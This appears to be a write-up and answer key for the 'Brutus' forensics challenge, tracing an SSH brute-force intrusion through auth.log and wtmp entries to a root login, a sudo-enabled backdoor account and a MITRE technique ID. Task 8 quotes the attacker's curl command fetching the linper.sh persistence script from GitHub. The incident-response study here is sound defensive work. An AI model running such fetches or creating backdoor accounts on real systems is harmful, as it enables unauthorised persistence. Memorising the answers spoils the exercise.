# Brutus — Investigation Notes

## Task 1 — Attacker IP Address

**Answer:** `65.2.161.68`

**Investigation steps:**

1. Opened `auth.log` in the terminal.
2. Used `cat auth.log` to inspect the authentication logs.
3. Looked for repeated failed SSH login attempts.
4. Identified the IP address appearing repeatedly in the failed authentication entries.

**Result:** `65.2.161.68`

## Task 2 — Compromised Account

**Answer:** `root`

**Command used:**

```bash
grep -i "accepted" auth.log
```

**Investigation steps:**

1. Searched the authentication log for successful SSH authentication entries.
2. Compared the successful login IP addresses with the previously identified attacker IP.
3. Identified successful authentication to the root account.

Relevant log entries:

```text
Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2

Mar  6 06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
```

**Result:** `root`

## Task 3 — Manual SSH Login Timestamp

**Answer:** `2024-03-06 06:32:45 UTC`

**Command used:**

```bash
python3 utmp.py "wtmp" | column -t
```

**Investigation steps:**

1. Used the Python utility to read the `wtmp` artifact.
2. Inspected the login sessions.
3. Identified the session associated with the attacker's IP address.
4. Checked the corresponding login timestamp.
5. Converted the timestamp from UTC+4 to UTC.

**Result:** `2024-03-06 06:32:45 UTC`

## Task 4 — SSH Session Number

**Answer:** `37`

**Command used:**

```bash
grep "root" auth.log
```

**Investigation steps:**

1. Searched the authentication logs for root-related entries.
2. Located the successful login from the attacker's IP address.
3. Distinguished the interactive login from the earlier automated authentication.
4. Inspected the session creation entry.

Relevant evidence:

```text
Mar  6 06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2

Mar  6 06:32:44 sshd[2491]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)

Mar  6 06:32:44 systemd-logind[411]: New session 37 of user root.
```

**Result:** `37`

## Task 5 — New Backdoor Account

**Answer:** `cyberjunkie`

**Investigation approach:**

Searched the authentication logs for user-related activity and inspected entries showing account creation and modification.

Relevant evidence:

```text
new user: name=cyberjunkie, UID=1002, GID=1002, home=/home/cyberjunkie, shell=/bin/bash, from=/dev/pts/1

Mar  6 06:34:31 chfn[2605]: changed user 'cyberjunkie' information

Mar  6 06:35:15 usermod[2628]: add 'cyberjunkie' to group 'sudo'

Mar  6 06:35:15 usermod[2628]: add 'cyberjunkie' to shadow group 'sudo'
```

**Result:** `cyberjunkie`

## Task 6 — MITRE ATT&CK Persistence Sub-technique

**Answer:** `T1136.001`

**Investigation approach:**

1. Identified that the attacker created a new local user account.
2. Researched the corresponding MITRE ATT&CK persistence technique.
3. Matched the activity to **Create Account: Local Account**.

**Result:** `T1136.001`

## Task 7 — First SSH Session End Time

**Answer:** `2024-03-06 06:37:24`

**Investigation steps:**

1. Searched the authentication logs for root-related entries.
2. Located the attacker's initial SSH session.
3. Inspected the corresponding session termination entry.
4. Recorded the disconnection timestamp.

**Result:** `2024-03-06 06:37:24`

## Task 8 — Sudo Command

**Answer:**

```bash
/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

**Command used to investigate:**

```bash
grep -i "sudo" auth.log
```

**Investigation steps:**

1. Searched `auth.log` for sudo-related entries.
2. Inspected commands executed with elevated privileges.
3. Identified the curl command used to retrieve a remote script.

**Result:** The attacker used `curl` to download `linper.sh` from GitHub.